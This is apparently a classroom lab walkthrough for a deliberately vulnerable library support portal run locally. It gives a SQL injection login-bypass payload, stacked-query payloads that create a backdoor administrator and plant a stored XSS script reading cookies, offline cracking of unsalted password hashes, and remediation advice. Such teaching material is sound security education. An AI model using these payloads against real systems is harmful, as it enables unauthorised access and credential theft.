# Walkthrough — the "Médiathèque" support portal

> **Imaginary, didactic scenario.** The application in this repository plays the
> role of the *support portal of the city library of a small town*. A support
> team (the "operators") triages reported incidents. This walkthrough chains the
> three vulnerabilities, exactly as presented in class. Everything below is run
> **locally**, against your own instance.

## Cast

| Role | Detail |
|---|---|
| Target | `http://localhost:8080` (this app, default SQLite backend) |
| Initial operator | `operateur@ifapme.be` / `password` (created by the seed) |
| Attacker | anyone who can reach the login page |

## 0. Setup

```bash
make run        # starts the app on http://localhost:8080
sqlite3 data/ticketing.db "SELECT email, password_hash FROM operators;"
# operateur@ifapme.be|5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
```

> At least one operator must exist for the seed to be skipped. Delete
> `data/ticketing.db` to start fresh and let the app re-create the seeded
> operator.

## 1. Recon

The navigation exposes a technician area at `/tickets` that redirects to
`/login`. We open `http://localhost:8080/login`.

## 2. Bypass the authentication (SQL injection)

In the **email** field, type:

```
' OR '1'='1' --
```

and any password. The query run by the server becomes:

```sql
SELECT ... FROM operators WHERE email = '' OR '1'='1' --' AND password_hash = '...'
```

The condition is always true; we are logged in as the **first operator**
(`operateur@ifapme.be`). Details: [`sql-injection/README.md`](sql-injection/README.md).

> The login field is a plain `type="text"` in this lab so you can paste the
> payload straight in. On a real target it is often `<input type="email">`,
> which the browser blocks — bypass it with DevTools/an intercepting proxy: the
> server still receives whatever you send.

> In a browser you just fill the form. From the command line, remember the form
> also sends a `csrf_token`, so fetch `GET /login` first and reuse the
> `csrf_token` cookie/field.

## 3. Add a backdoor administrator (stacked query, SQLite)

Still in the email field, submit:

```
'; INSERT INTO operators(email, first_name, last_name, password_hash, active, created_at)
   VALUES ('evil@example.org','Evil','Admin','c0fa141c657cce66ec88a9a6d56dab84feae35c2301dfed4b240528df8b8d6e1',1,'2026-01-01 00:00:00'); --
```

The login itself answers "invalid credentials" — but the `INSERT` executes.
Verify:

```bash
sqlite3 data/ticketing.db "SELECT email FROM operators;"
# operateur@ifapme.be
# evil@example.org
```

You can now log in normally as `evil@example.org` / `pwned`.

## 4. Plant a stored XSS (stacked query, SQLite)

Same trick, writing a ticket whose title carries a payload:

```
'; INSERT INTO tickets(public_token, title, description, reporter_name, reporter_email, status, created_at, updated_at)
   VALUES ('pwned','<script>alert(document.cookie)</script>','x','','','new','2026-01-01 00:00:00','2026-01-01 00:00:00'); --
```

Open `http://localhost:8080/tickets/pwned`: the script runs in the browser.
Details: [`stored-xss/README.md`](stored-xss/README.md).

## 5. Crack a weak password offline

Steal the hash dump (`SELECT email, password_hash FROM operators;`) — or grab it
through the SQL injection — then recover weak ones with the committed wordlist:

```bash
cd docs/vulnerabilities/unsalted-hashing
./bruteforce.sh 5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
# Found after 1 attempt(s): password

./bruteforce.sh c0fa141c657cce66ec88a9a6d56dab84feae35c2301dfed4b240528df8b8d6e1
# Found after 11 attempt(s): pwned
```

The script takes the **SHA-256 hash directly** and tries every line of
`wordlist.txt`:

```bash
./bruteforce.sh <sha256-hex> [wordlist]
```

Because the hash is **unsalted and fast**, this is instantaneous for any weak
password — and tools like `hashcat` scale it massively. Details:
[`unsalted-hashing/README.md`](unsalted-hashing/README.md).

## 6. Remediation (what the exercise asks you to do)

- **SQL injection** → parameterized statements; never concatenate input.
- **Password storage** → salted, slow KDF (PBKDF2/bcrypt/Argon2id).
- **XSS** → let `html/template` escape; remove `safeHTML`.
- **Defense in depth** → least privilege for the DB user, restrict stacked
  statements, add CSP, monitor operator creation.

> ⚠️ On PostgreSQL (non-default backend), the stacked queries of steps 3 and 4
> are rejected: `pgx` prepares the statement and PostgreSQL refuses multiple
> commands. Only the `SELECT`-based attacks work there out of the box.
